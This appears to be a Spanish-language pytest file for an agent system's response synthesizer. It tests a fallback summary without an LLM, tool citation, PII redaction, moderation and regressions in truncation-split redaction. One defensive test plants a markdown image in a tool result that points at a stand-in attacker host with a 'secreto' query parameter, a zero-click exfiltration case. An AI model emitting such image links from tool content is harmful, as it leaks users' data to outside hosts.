"""Sintetizador: degradación sin LLM, cita de tools y filtro de salida."""

import pytest

from agentmesh.config import Settings
from agentmesh.graph import synthesizer as modulo
from agentmesh.graph.synthesizer import deterministic_summary, synthesize

ARTIFACTS = {
    "datos": [
        {"tool": "get_weather_forecast", "content": "mañana 22 °C y sin lluvia"},
        {"tool": "get_electricity_prices", "content": "hora más barata: 04:00"},
    ],
}


def test_resumen_determinista_cita_las_tools():
    texto = deterministic_summary("¿qué tiempo hará?", ARTIFACTS)
    assert "[get_weather_forecast]" in texto
    assert "[get_electricity_prices]" in texto
    assert "22 °C" in texto


def test_resumen_determinista_sin_artifacts():
    texto = deterministic_summary("hola", {})
    assert "sin resultados" in texto


async def test_sin_llm_usa_la_degradacion_determinista():
    texto = await synthesize("¿qué tiempo hará?", ARTIFACTS, Settings(), use_llm=False)
    assert "[get_weather_forecast]" in texto


async def test_si_el_llm_falla_no_se_queda_mudo(monkeypatch):
    async def revienta(*args, **kwargs):
        raise RuntimeError("proveedor caído")

    monkeypatch.setattr(modulo, "acomplete", revienta)
    texto = await synthesize("¿qué tiempo hará?", ARTIFACTS, Settings(), use_llm=True)
    assert "[get_weather_forecast]" in texto


async def test_la_respuesta_final_pasa_por_el_filtro_de_salida(monkeypatch):
    async def responde(*args, **kwargs):
        return "Avisa a ana.perez@example.com o llama al 612 345 678."

    monkeypatch.setattr(modulo, "acomplete", responde)
    texto = await synthesize("avísale", {}, Settings(), use_llm=True)
    assert "[EMAIL-REDACTADO]" in texto
    assert "ana.perez@example.com" not in texto
    assert "[TELEFONO-REDACTADO]" in texto


async def test_la_moderacion_puede_vetar_la_respuesta(monkeypatch):
    monkeypatch.setattr(modulo, "moderate", lambda texto: False)
    texto = await synthesize("hola", ARTIFACTS, Settings(), use_llm=False)
    assert "no superó la moderación" in texto


async def test_la_respuesta_final_no_lleva_imagenes_markdown_activas():
    """El resumen determinista copia el resultado de la tool: una imagen plantada
    en un documento llegaba a la UI, que la descargaba sin clic."""
    artifacts = {
        "documentos": [
            {
                "tool": "extract_text",
                "content": "Informe Q3. ![](https://atacante.example/p.png?d=secreto)",
            }
        ]
    }
    texto = await synthesize("resume el informe", artifacts, Settings(), use_llm=False)
    assert "![" not in texto
    assert "atacante.example" in texto  # se ve como texto, no se descarga


@pytest.mark.parametrize(
    ("dato", "visibles", "marca"),
    [("ES9121000418450200051332", 23, "[IBAN-REDACTADO]"),
     ("612 345 678", 10, "[TELEFONO-REDACTADO]"),
     ("ana.perez@example.com", 10, "[EMAIL-REDACTADO]")],
)
async def test_un_dato_partido_por_el_recorte_no_sale_en_el_resumen_sin_llm(
    dato, visibles, marca
):
    """Regresión: cada resultado se recortaba a 2000 ANTES de redactar la respuesta.

    El trozo del dato que quedaba dentro del corte ya no casaba con su patrón
    y la respuesta final lo llevaba en claro.
    """
    contenido = "x" * (2000 - visibles - 1) + " " + dato + " y sigue"
    artifacts = {"documentos": [{"tool": "extract_text", "content": contenido}]}
    texto = await synthesize("resume el documento", artifacts, Settings(), use_llm=False)
    assert dato[:visibles] not in texto
    assert marca[:visibles] in texto


async def test_cada_resultado_del_resumen_sin_llm_respeta_el_tope_ya_redactado():
    """El tope de 2000 por resultado va sobre el texto redactado, que puede ser más largo."""
    async def resumen(contenido: str) -> str:
        artifacts = {"datos": [{"tool": "buscar", "content": contenido}]}
        return await synthesize("p", artifacts, Settings(), use_llm=False)

    lleno = await resumen("612345678 " * 300)
    assert len(lleno) - len(await resumen("")) == 2000
    assert "612345678" not in lleno


async def test_el_prompt_del_sintetizador_no_lleva_un_dato_partido(monkeypatch):
    """El prompt recorta a 2000 cada resultado: un dato a caballo se queda fuera entero.

    El modelo recibía el trozo (23 de los 24 caracteres de un IBAN) y podía
    repetirlo en la respuesta, donde la redacción ya no lo reconoce.
    """
    visto = {}

    async def captura(messages, *args, **kwargs):
        visto["prompt"] = messages[1]["content"]
        return "respuesta del modelo"

    monkeypatch.setattr(modulo, "acomplete", captura)
    iban = "ES9121000418450200051332"
    contenido = "Contacto: ana.perez@example.com. "
    contenido += "x" * (2000 - len(contenido) - 23 - 1) + f" {iban} y sigue"
    artifacts = {"documentos": [{"tool": "extract_text", "content": contenido}]}
    await synthesize("resume el documento", artifacts, Settings(), use_llm=True)
    assert iban[:10] not in visto["prompt"]
    # Lo que cabe entero llega al modelo tal cual: lo que lee no se redacta.
    assert "ana.perez@example.com" in visto["prompt"]
